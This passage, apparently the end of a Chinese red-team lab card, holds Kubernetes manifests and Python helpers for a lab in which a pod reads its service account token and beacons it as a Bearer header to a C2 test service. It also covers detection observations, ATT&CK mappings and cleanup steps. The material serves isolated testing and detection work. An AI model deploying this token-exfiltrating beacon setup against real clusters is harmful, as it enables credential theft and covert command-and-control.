    - Egress
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: allow-c2-egress-only
  namespace: {ns}
spec:
  podSelector:
    matchLabels:
      app: cskf-beacon
  policyTypes:
    - Egress
  egress:
    - to:
        - podSelector:
            matchLabels:
              app: cskf-c2-lab
      ports:
        - protocol: TCP
          port: {c2_port}
  # RBAC 观察阶段可临时增加指向集群 API CIDR 的 egress 规则，观察后删除该规则。
"""

MANIFEST_PODS = """apiVersion: v1
kind: Pod
metadata:
  name: {pod}
  namespace: {ns}
  labels:
    app: cskf-beacon
spec:
  serviceAccountName: {sa}
  automountServiceAccountToken: true
  restartPolicy: Never
  securityContext:
    runAsNonRoot: true
    seccompProfile:
      type: RuntimeDefault
  containers:
    - name: beacon
      image: {image}
      imagePullPolicy: IfNotPresent
      command: ["python3", "/lab/Pod回连与令牌读取.py"]
      env:
        - name: CSKF_C2_HOST
          value: "{c2_host}"
        - name: CSKF_C2_PORT
          value: "{c2_port}"
        - name: CSKF_URI_POLL
          value: "{uri_poll}"
        - name: CSKF_INTERVAL_SEC
          value: "{interval_sec}"
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
---
apiVersion: v1
kind: Pod
metadata:
  name: {pod}-baseline
  namespace: {ns}
  labels:
    app: cskf-beacon-baseline
spec:
  serviceAccountName: {sa}
  automountServiceAccountToken: false
  restartPolicy: Never
  securityContext:
    runAsNonRoot: true
  containers:
    - name: baseline
      image: {image}
      imagePullPolicy: IfNotPresent
      command: ["python3", "/lab/Pod回连与令牌读取.py"]
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
"""
```
条件：见卡头前提；CNI 须支持 `NetworkPolicy`（kind 默认 kindnet 不支持策略执行，验证 NetworkPolicy 拦截需 Cilium/Calico 等支持策略的 CNI）；自建测试镜像须以非 root `USER` 运行并内置 `/lab/Pod回连与令牌读取.py`。
检测/噪声：CNI/Hubble/Cilium 可观测默认拒绝丢弃的 egress 与仅放行到 `<C2_HOST>:<C2_PORT>` 的流；baseline Pod 无投影令牌挂载，只触发 `E_NOT_FOUND` 日志与文件访问失败。

### 12. C2 测试服务模板、清单渲染与安全写盘

本段给出 `40-c2-service.yaml` 提供带 `app: cskf-c2-lab` 标签的靶场服务与端口，随后实现 `render_manifests`（四份模板渲染与关键字段核对）、`write_manifests`（`0600` 独占创建、拒绝覆盖并记 `manifest.written`）与模块入口。程序不创建真实 C2 服务，观察 200/401/403 时由自建 D04 测试服务替换 `http.server` 命令。

```python
# Pod回连与令牌读取.py 第 12/12 段：C2 测试服务模板、清单渲染与安全写盘
MANIFEST_C2 = """apiVersion: apps/v1
kind: Deployment
metadata:
  name: cskf-c2-lab
  namespace: {ns}
spec:
  replicas: 1
  selector:
    matchLabels:
      app: cskf-c2-lab
  template:
    metadata:
      labels:
        app: cskf-c2-lab
    spec:
      containers:
        - name: c2-lab
          image: {image}
          imagePullPolicy: IfNotPresent
          # 仅作连通性基线；观察 200/401/403 时替换为自建 D04 测试服务
          command: ["python3", "-m", "http.server", "{c2_port}", "--bind", "0.0.0.0"]
---
apiVersion: v1
kind: Service
metadata:
  name: cskf-c2-lab
  namespace: {ns}
spec:
  selector:
    app: cskf-c2-lab
  ports:
    - protocol: TCP
      port: {c2_port}
      targetPort: {c2_port}
"""

def render_manifests(cfg: Config) -> dict[str, str]:
    """按校验后的配置渲染四份 YAML；残留未替换字段或关键安全字段缺失归 E_VERIFY。"""
    values = {
        "ns": cfg.ns, "sa": cfg.sa, "pod": cfg.pod, "image": cfg.image,
        "c2_host": cfg.c2_host, "c2_port": cfg.c2_port,
        "uri_poll": cfg.uri_poll, "interval_sec": cfg.interval_sec,
    }
    rendered = {
        "00-namespace-sa.yaml": MANIFEST_NS_SA.format(**values),
        "10-rbac.yaml": MANIFEST_RBAC.format(**values),
        "20-networkpolicy.yaml": MANIFEST_NETPOL.format(**values),
        "30-pod.yaml": MANIFEST_PODS.format(**values),
        "40-c2-service.yaml": MANIFEST_C2.format(**values),
    }
    for name, content in rendered.items():
        # 空选择器 {} 是合法 YAML；剔除后才检查是否残留未替换的模板花括号
        if "{" in content.replace("{}", "") or "}" in content.replace("{}", ""):
            raise CheckError(EXIT_VERIFY, "E_VERIFY", f"清单残留未替换字段：{name}")
    if "automountServiceAccountToken: true" not in rendered["00-namespace-sa.yaml"]:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "服务账号清单缺少投影令牌开关")
    if "automountServiceAccountToken: false" not in rendered["30-pod.yaml"]:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "对照基线 Pod 未关闭投影令牌")
    if "runAsNonRoot: true" not in rendered["30-pod.yaml"]:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "Pod 清单缺少 runAsNonRoot")
    return rendered

def write_manifests(cfg: Config, out_dir: str) -> None:
    """把渲染后的清单写到指定目录（权限 0600、独占创建、不覆盖已有文件）。"""
    rendered = render_manifests(cfg)
    target = Path(out_dir)
    try:
        target.mkdir(parents=True, exist_ok=True)
    except PermissionError as exc:
        raise CheckError(EXIT_PERM, "E_PERM", "清单目录创建被拒") from exc
    except OSError as exc:
        raise CheckError(EXIT_INTERNAL, "E_INTERNAL",
                         f"清单目录创建失败：{exc.__class__.__name__}") from exc
    for name, content in rendered.items():
        try:
            # O_EXCL 拒绝覆盖，避免误改用户已有清单或其他 namespace 配置
            fd = os.open(str(target / name),
                         os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        except FileExistsError as exc:
            raise CheckError(EXIT_ARG, "E_ARG", f"清单已存在，拒绝覆盖：{name}") from exc
        except PermissionError as exc:
            raise CheckError(EXIT_PERM, "E_PERM", f"清单写入被拒：{name}") from exc
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            handle.write(content)
        emit_log("INFO", "manifest.written", EXIT_OK,
                 f"manifest written: {name}", bytes_count=len(content.encode("utf-8")))

if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
```
条件：见卡头前提；`--emit-manifests` 的目标目录须为靶场临时目录，不指向仓库目录；容器内 `0.0.0.0` 仅用于隔离靶场 Service 连通性，不对外暴露。
检测/噪声：清单写入产生本地文件创建（`0600`）与 `manifest.written` 自产日志；`kubectl apply --dry-run=client` 不改动集群，正式 `apply` 后由审计与 CNI 记录对象创建与网络规则。

## 预期行为与失败分支

靶场准备与观察命令链（仅在自建 kind/k3d/minikube 集群执行，`<NS>` 等占位值按靶场替换；`kubectl create token` 产生的短期令牌只作手工对照与 RBAC 验证，不粘贴到仓库、配置或日志）：

```bash
kubectl create namespace <NS>
kubectl create serviceaccount <SA_NAME> -n <NS>
kubectl create token <SA_NAME> -n <NS> --duration=15m
kubectl auth can-i --list --as=system:serviceaccount:<NS>:<SA_NAME>
python3 Pod回连与令牌读取.py --selftest
python3 Pod回连与令牌读取.py --emit-manifests <LAB_DIR> --ns <NS> --sa <SA_NAME> --pod <POD_NAME> --image <IMAGE> --c2-host <C2_HOST> --c2-port <C2_PORT> --uri-poll <URI_POLL> --interval-sec <INTERVAL_SEC>
kubectl apply --dry-run=client -f <LAB_DIR>
kubectl apply -f <LAB_DIR>
kubectl logs -n <NS> <POD_NAME>
kubectl logs -n <NS> <POD_NAME>-baseline
```

正常链路：`<POD_NAME>` 启动后 kubelet 挂载投影 `token`/`namespace`/`ca.crt`（`automountServiceAccountToken: true`），`token.read` 记录长度与 SHA-256 前 8 位指纹；随后按 `<INTERVAL_SEC>` 向 `http://<C2_HOST>:<C2_PORT>/<URI_POLL>` 发带 `Authorization: Bearer <TOKEN>` 的 GET（`beacon.recv`），并在允许 API egress 的观察 Pod 中用同一令牌得到 `/api` 200（`api.discovery`）与 `secrets` 列表 403（`api.forbidden`，属预期成功观测）。对照 Pod `<POD_NAME>-baseline` 设 `automountServiceAccountToken: false`，启动即触发 `E_NOT_FOUND` 而不产生任何回连。

| 情况 | 程序行为与判读 | 退出码 | 短码/事件 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不读配置、不读令牌、不联网 | 0 | `E_OK` |
| `--selftest` | 离线核对配置优先级、材料规则、HTTP 分类、RBAC 模型与 5 份清单渲染，末行 `self-check ok` | 0 | `E_OK`（`selftest.begin`/`selfcheck.ok`） |
| `--emit-manifests <LAB_DIR>` | 以 `0600` 独占写入 5 份 YAML；已存在文件拒绝覆盖 | 0 或 1 | `E_OK` / `E_ARG`（`manifest.written`） |
| 投影 Pod 且 C2 与 API 观察均符合预期 | `token.read` → `beacon.recv`（200/204）→ `api.discovery`（200）→ `api.forbidden`（403，预期）→ `loop.done` | 0 | `E_OK` |
| `automountServiceAccountToken: false` 对照基线 | `/var/run/secrets/kubernetes.io/serviceaccount/token` 不存在，启动阶段终止，无网络活动 | 1 | `E_NOT_FOUND`（`fatal`） |
| `401 Unauthorized`（令牌过期或 audience 不符） | 投影令牌 audience 为 `https://kubernetes.default.svc`；若自建 C2 校验 audience 或手工注入过期短期令牌，单轮记 `beacon.failed` 并继续，末轮仍失败则返回 4 | 4 | `E_AUTH`（`beacon.failed`） |
| `403 Forbidden`（RBAC 拒绝） | 越权路径 `/api/v1/namespaces/<namespace>/secrets` 返回 403 属预期成功观测（`api.forbidden`）；若 `/api` 或 Role 内 `pods get` 意外 403 则记 `api.failed` | 0 或 4 | `E_OK` / `E_PERM` |
| NetworkPolicy 默认拒绝拦截 | CNI 丢弃到 `<C2_HOST>:<C2_PORT>` 的数据包，客户端报 `i/o timeout`，记 `beacon.failed` | 2 | `E_TIMEOUT` |
| API DNS 解析失败 | `kubernetes.default.svc` 无法解析或 CoreDNS 不可达（常见于默认拒绝策略未放行 API egress），记 `api.failed` | 2 | `E_NET` |
| TLS 校验失败或 `ca.crt` 非法 | 投影 `ca.crt` 缺 PEM 标记或证书与 API 主机名不匹配，记 `api.failed` | 3 | `E_VERIFY` |
| 显式配置缺失、参数越界、K8s 名称非法 | 启动阶段拒绝，不进入网络流程 | 1 | `E_ARG` |
| 配置 JSON 非法、字段类型不符、响应体超限 | JSON 语法/BOM/重复键归 `E_JSON`；类型不符/令牌格式归 `E_VERIFY`；响应体超 64 KiB 归 `E_FRAME` | 3 | `E_JSON` / `E_VERIFY` / `E_FRAME` |
| 配置、投影文件或清单目录权限被拒 | 受控错误返回，不打印令牌原文 | 4 | `E_PERM` |

## 对应检测观测

以下观测点对应清单行要求，字段与事件以实际 Kubernetes 版本、CNI 与审计策略为准；本卡未实机采集，规则名与阈值**写卡时回填**，库内 [C2流量与协议特征/检测映射.md](../C2流量与协议特征/检测映射.md) 可作流量侧对照。

- **Pod egress 连接与 DNS 查询（CNI/Hubble/Cilium 或 NetworkPolicy 日志）**：关注源 `<NS>/<POD_NAME>`、目标 `<C2_HOST>:<C2_PORT>`、TCP egress 与 `<INTERVAL_SEC>` 周期节律；默认拒绝策略 `default-deny-all` 对未放行目标的丢弃记录，以及 `allow-c2-egress-only` 对 `app: cskf-c2-lab` 的放行记录。Hubble/Cilium 可关联 Pod 标签、ServiceAccount 身份、目的 L4/L7 信息与策略判定；CoreDNS/解析器日志可见 `<C2_HOST>` 与 `kubernetes.default.svc` 的周期查询。HTTP 侧可用自建代理或抓包观察 `<URI_POLL>`、`User-Agent: CSKF-Lab-Pod/1.0`、`X-Pod-Namespace` 与 `Authorization: Bearer` 头（注意常规 Web 访问日志通常不记录 Authorization 值，且采集含令牌的报文须先脱敏）。误报面：健康检查、业务出站与合法服务发现；需结合 Projected token 读取与 RBAC 403 关联判断。
- **kube-apiserver 审计与认证链**：启用 `Metadata` 或 `RequestResponse` 审计策略后，可查 `user.username = system:serviceaccount:<NS>:<SA_NAME>`、`user.groups` 含 `system:serviceaccounts` 与 `system:serviceaccounts:<NS>`；`authentication.k8s.io` 的 `tokenreviews` 认证判定与 `get` API 路径（`/api`、`/api/v1/namespaces/<NS>/secrets`）、`verb=get/list`、`responseStatus.code=401/403`、`responseStatus.reason=Unauthorized/Forbidden`。短时间批量 `403` 是 RBAC 越权探测线索；`RequestResponse` 会记录请求头，采集与归档前必须脱敏 Bearer 令牌。审计策略配置方法见 Kubernetes 官方文档（文末）。
- **容器内令牌文件访问（Falco/eBPF）**： Falco 自定义规则或 eBPF 探针可观测到容器内进程对 `/var/run/secrets/kubernetes.io/serviceaccount/token`、`namespace`、`ca.crt` 的 `openat`/`read`；关联容器 ID、Pod 名与同一进程后续的 `connect`/`sendto` 出站，可区分“业务客户端读取自身令牌”与“异常进程读令牌后向未知 `<C2_HOST>` 周期回连”。误报面：Kubernetes 客户端库、operator、sidecar 与 CSI 驱动都会正常读取投影令牌；判据是进程镜像基线、目标地址是否属于白名单与是否伴随批量 403。
- **ATT&CK 回填**：`T1528`（Steal Application Access Token，对应读取并复用投影服务账号令牌）、`T1552.001`（Unsecured Credentials: Credentials In Files，对应容器内可读的令牌文件）、`T1613`（Container and Resource Discovery，对应 `/api` 与 RBAC 权限探测）、`T1071.001`（Application Layer Protocol: Web Protocols，对应周期 HTTP `<URI_POLL>` 回连）。四者均属 Command and Control / Credential Access / Discovery 战术下的官方编号，仅作出处标注；本卡专属检测规则名与告警阈值**写卡时回填**。

## 清理与回滚

- **删除实验 namespace（主清理）**：执行 `kubectl delete namespace <NS>`，一次性移除 Namespace、`<SA_NAME>`、Role/RoleBinding、NetworkPolicy、`<POD_NAME>`、`<POD_NAME>-baseline` 与 C2 测试 Service/Deployment。复验 `kubectl get namespace <NS>` 返回 `NotFound`；若 `<NS>` 为复用 namespace，改用 `kubectl delete -f <LAB_DIR> --ignore-not-found` 并逐项核对 `kubectl get all,networkpolicy,serviceaccount -n <NS>` 无实验残留。
- **恢复 NetworkPolicy 与临时观察规则**：若原 namespace 已有策略，操作前先 `kubectl get networkpolicy -n <NS> -o yaml > <POLICY_BACKUP>`，清理时按备份恢复；RBAC 观察阶段临时增加的 API egress 规则须在观察后立即删除，并确认默认拒绝策略仍生效。
- **短期令牌与凭据**：`kubectl create token <SA_NAME> -n <NS> --duration=15m` 生成的令牌到期自动失效；如怀疑泄漏，删除 `<SA_NAME>` 或重建服务账号使其立即失效。任何临时令牌、含 `Authorization` 头的调试记录、抓包文件与 `cskf.json` 均不得入库，实验后删除并核对工作区无残留。
- **本地产物与环境变量**：删除 `<LAB_DIR>` 清单目录、重定向的 `stderr` 日志、`__pycache__` 与 `cskf.json`；在 Bash 执行 `unset CSKF_CONFIG CSKF_C2_HOST CSKF_C2_PORT CSKF_URI_POLL CSKF_INTERVAL_SEC CSKF_NS CSKF_SA CSKF_POD CSKF_IMAGE CSKF_LOG_LEVEL`，复核 `env | grep '^CSKF_'` 为空。若临时启用 Hubble/Cilium 流日志或调整审计策略，按测试前基线恢复并确认采集配置一致。
- **最终复验**：`python3 Pod回连与令牌读取.py --selftest` 退出 0；`kubectl get namespace <NS>` 无残留；仓库中只保留本卡 Markdown，无二进制、令牌、清单临时目录或日志提交。

## 来源与许可

### 库内文件

- [数据契约](../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)（R-C2X-272 需求行与交付约定）、[代码卡 README](README.md)（目录用途与认领状态；本次按限制只写目标卡文件，未改 README 与交接清单）。
- [跨平台C2植入体骨架](跨平台C2植入体骨架.md)（`<URI_POLL>`、`<INTERVAL_SEC>` 与 D02 `<URI>`/`<BEACON_INTERVAL>` 的命名对照）、[协议与帧格式约定](协议与帧格式约定.md)、[server/API契约](server/API契约.md)、[C2流量与协议特征/检测映射.md](../C2流量与协议特征/检测映射.md)、[控制通道与远程任务 README](../README.md)。

### 官方文档与标准（仅作机制出处；写卡时未联网复核当前页面内容）

| 标题 | 发布者 | 原始地址 | 核对内容 |
| --- | --- | --- | --- |
| Service Accounts Admin / Projected ServiceAccount Tokens | Kubernetes | <https://kubernetes.io/docs/reference/access-authn-authz/service-accounts-admin/> | `automountServiceAccountToken`、TokenRequest API、`/var/run/secrets/kubernetes.io/serviceaccount/{token,namespace,ca.crt}` 与 audience |
| Network Policies | Kubernetes | <https://kubernetes.io/docs/concepts/services-networking/network-policies/> | 默认拒绝 Ingress/Egress、Pod selector 与端口级 egress 放行 |
| Role-Based Access Control | Kubernetes | <https://kubernetes.io/docs/reference/access-authn-authz/rbac/> | Role/RoleBinding、`kubectl auth can-i --as=system:serviceaccount:<NS>:<SA_NAME>` |
| Audit Logging | Kubernetes | <https://kubernetes.io/docs/tasks/debug/debug-cluster/audit/> | kube-apiserver 审计级别、`user.username`、`requestURI`、`responseStatus.code` 与 `tokenreviews` 相关记录 |
| MITRE ATT&CK：T1528 / T1552.001 / T1613 / T1071.001 | The MITRE Corporation | <https://attack.mitre.org/techniques/T1528/> ；<https://attack.mitre.org/techniques/T1552/001/> ；<https://attack.mitre.org/techniques/T1613/> ；<https://attack.mitre.org/techniques/T1071/001/> | 令牌窃取、文件中凭据、容器与资源发现、Web 协议 C2 编号对照 |
| RFC 9110 / RFC 8259 | RFC Editor | <https://www.rfc-editor.org/rfc/rfc9110> ；<https://www.rfc-editor.org/rfc/rfc8259> | HTTP 401/403/429/503 状态码语义与 JSON 语法 |

### 许可

本文与所附 Python 单文件为项目原创内容，采用 MIT 许可（项目补写），编写日期 2026-12-23。文中引用的 Kubernetes、Cilium/Hubble、Falco、MITRE ATT&CK 与 RFC 名称、编号及 URL 归各自发布方所有，仅作出处标注；第三方组件使用与分发遵守其原许可。示例中的 `127.0.0.1`、`8443`、`/poll`、`cskf-lab`、`lab-python:3.11` 与虚构日志指纹均为隔离靶场占位或示意值，不含真实 C2 地址、令牌、凭据、密钥与集群资产信息。

取得日期：2026-12-23。
